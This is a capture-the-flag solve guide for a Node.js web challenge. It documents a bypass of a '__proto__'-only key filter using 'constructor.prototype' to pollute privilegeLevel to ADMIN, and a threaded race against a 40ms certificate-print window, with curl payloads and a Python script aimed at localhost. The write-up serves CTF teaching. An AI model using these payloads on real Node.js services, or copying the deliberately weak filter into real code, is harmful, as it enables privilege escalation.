# mau's adventure — Solve Guide

**Spoilers.** Full technical walkthrough and reference exploit documentation.  
Reference exploit script: [`solver/exploit.py`](../solver/exploit.py).

---

## 1. Recon

Reviewing the provided source code (`server.js` and `index.html`):

1. **Stateful Academic Prerequisites**:
   In `server.js`, `verifyExamAuthorization(req, state)` validates:
   - `state.inventory.includes('KTM')` — The student must hold the physical biometric KTM card.
   - `state.tv.channel === targetChannel && state.tv.frequency === targetFreq` — The workstation receiver must be tuned to Channel 4 with the dynamic frequency assigned at session creation.
   - `resolveExamPrivilege(state.studentId)` — The student must possess academic administrator authorization.

2. **The Prototype Pollution Vector**:
   In `POST /api/terminal/save`:
   ```javascript
   const BLOCKED_KEYS = new Set(['__proto__']);

   function deepApply(target, source) {
     if (!source || typeof source !== 'object') return;
     for (const key of Object.getOwnPropertyNames(source)) {
       if (BLOCKED_KEYS.has(key)) continue;
       if (source[key] && typeof source[key] === 'object' && !Array.isArray(source[key])) {
         if (!target[key] || typeof target[key] !== 'object') target[key] = {};
         deepApply(target[key], source[key]);
       } else {
         target[key] = source[key];
       }
     }
   }
   ```
   `BLOCKED_KEYS` only filters `__proto__`. The standard JavaScript prototype traversal via `constructor.prototype` is unblocked.

3. **Sink Decoupling & The Null-Prototype Decoy**:
   - `POST /api/admin/legacy-verify` calls `legacyRoleCheck()`, which builds an object with `Object.create(null)`. Because it has no prototype, prototype pollution cannot touch it.
   - The real authority check in `verifyExamAuthorization()` calls `resolveExamPrivilege(state.studentId)`:
     ```javascript
     const scheduleCache = new Map();
     function getScheduleCacheEntry(studentId) {
       if (!scheduleCache.has(studentId)) {
         scheduleCache.set(studentId, {});
       }
       return scheduleCache.get(studentId);
     }
     function resolveExamPrivilege(studentId) {
       const entry = getScheduleCacheEntry(studentId);
       return entry.privilegeLevel === 'ADMIN' || entry.privilegeLevel === 'ACADEMIC_ADMINISTRATOR';
     }
     ```
     `entry` is a plain `{}` object inheriting from `Object.prototype`. Polluting `Object.prototype.privilegeLevel = 'ADMIN'` elevates Mau's clearance to administrator level!

4. **The Race Condition / Dual-Registrar Quorum**:
   `GET /internal/certificate/print` contains a simulated 40ms print queue delay:
   ```javascript
   const already = await certStore.get(state.studentId);
   if (already) return res.status(409).json({ success: false, error: 'Certificate already issued' });

   await new Promise((resolve) => setTimeout(resolve, 40));
   const result = await certStore.issue(state.studentId);
   ```
   The `certStore.issue()` method requires `current >= 2` requests to land simultaneously:
   - Request 1 receives: `"Provisional academic copy logged. Flag withheld pending dual-registrar concurrent validation."`
   - Request 2 (landing within the 40ms window) triggers the dual-registrar quorum (`quorum: true`) and releases the flag!

---

## 2. Step-by-Step Exploitation

### Step 1: Initialize Session & Capture Dynamic Frequency
```bash
curl -s -c cookies.txt http://127.0.0.1:8080/api/session
```
Read `gameState.studentId` (e.g. `220604104`) and `gameState.broadcastConfig` (e.g. Channel 4 @ `98.2 MHz`).

### Step 2: Fulfill In-Game Prerequisites (FSM Traversal)
Perform the valid state machine actions:
```bash
# 1. Grab Kos Key from laundry basket
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"PICKUP","item":"KOS_KEY"}'

# 2. Unlock Kos Door 104
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"UNLOCK","door":"DOOR_104"}'

# 3. Move to Office -> Misery Town -> Timesville (Library)
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"MOVE","room":"OFFICE"}'
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"MOVE","room":"MISERY_TOWN"}'
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"MOVE","room":"TIMESVILLE"}'

# 4. Discover 3 research clues
for i in 1 2 3; do
  curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
    -H "Content-Type: application/json" -d '{"action":"CLUE_DISCOVERED"}'
done

# 5. Descend into Void and reclaim KTM
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"MOVE","room":"UNDERWORLD"}'
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"PICKUP","item":"KTM"}'

# 6. Return to Kos Bedroom and tune CRT TV
for room in TIMESVILLE MISERY_TOWN OFFICE PLAYROOM; do
  curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
    -H "Content-Type: application/json" -d "{\"action\":\"MOVE\",\"room\":\"$room\"}"
done
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/game/action \
  -H "Content-Type: application/json" -d '{"action":"TUNE_TV","channel":4,"frequency":98.2}'
```

### Step 3: Exploit Prototype Pollution
Bypass `BLOCKED_KEYS` using `constructor.prototype`:
```bash
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/terminal/save \
  -H "Content-Type: application/json" \
  -d '{"config":{"constructor":{"prototype":{"privilegeLevel":"ADMIN"}}}}'
```

### Step 4: Verify Administrator Privilege
```bash
curl -s -b cookies.txt -c cookies.txt -X POST http://127.0.0.1:8080/api/admin/verify
# Response: {"success":true,"role":"ACADEMIC_ADMINISTRATOR","clearance":10,"message":"Academic clearance verified. Examination record approved."}
```

### Step 5: Execute Concurrent Race Attack
Send parallel requests to hit the 40ms race window:
```python
import base64
from concurrent.futures import ThreadPoolExecutor
import requests

s = requests.Session()
# (After establishing session and executing steps 1-4)
def fetch_cert():
    return s.get("http://127.0.0.1:8080/internal/certificate/print")

with ThreadPoolExecutor(max_workers=8) as ex:
    responses = [f.result() for f in [ex.submit(fetch_cert) for _ in range(6)]]

for r in responses:
    if r.status_code == 200 and r.json().get("quorum") is True:
        b64_cert = r.json().get("certificate")
        assert b64_cert, "Certificate must be present in response"
        with open("certificate.png", "wb") as f:
            f.write(base64.b64decode(b64_cert))
        print("[+] Quorum reached! Certificate saved to certificate.png")
        print("[+] Note: Plaintext flag is NOT in the JSON. Inspect certificate.png to view the flag!")
```

---

## 3. Tested Dead Ends & Pitfalls

| Attempt | Result | Explanation |
| --- | --- | --- |
| Direct `{"role":"ADMIN"}` in terminal save | HTTP 403 on verify | Does not pollute prototype; terminalConfig is distinct from scheduleCache |
| `{"__proto__":{"privilegeLevel":"ADMIN"}}` | Silent No-op | Blocked by `BLOCKED_KEYS = new Set(['__proto__'])` |
| Targeting `/api/admin/legacy-verify` | HTTP 403 | Uses `Object.create(null)` decoy; immune to prototype pollution |
| Directly curling `/api/certificate/print` | HTTP 404 | Public route decommissioned; must access `/internal/certificate/print` |
| Calling `/internal/certificate/print` sequentially | HTTP 409 | First request provisional; subsequent requests rejected without quorum |
| Expecting plaintext flag in JSON | None | Flag is only rendered inside the certificate image |
| Skipping KTM or TV tuning | HTTP 403 | Strict FSM validation checks `inventory` and `tv` state |

---

## One-Line Summary

```
FSM Room Run (KTM + TV Ch 4) + constructor.prototype.privilegeLevel='ADMIN' + Concurrent Race on /internal/certificate/print -> Certificate PNG Image (Inspect image to view Flag)
```
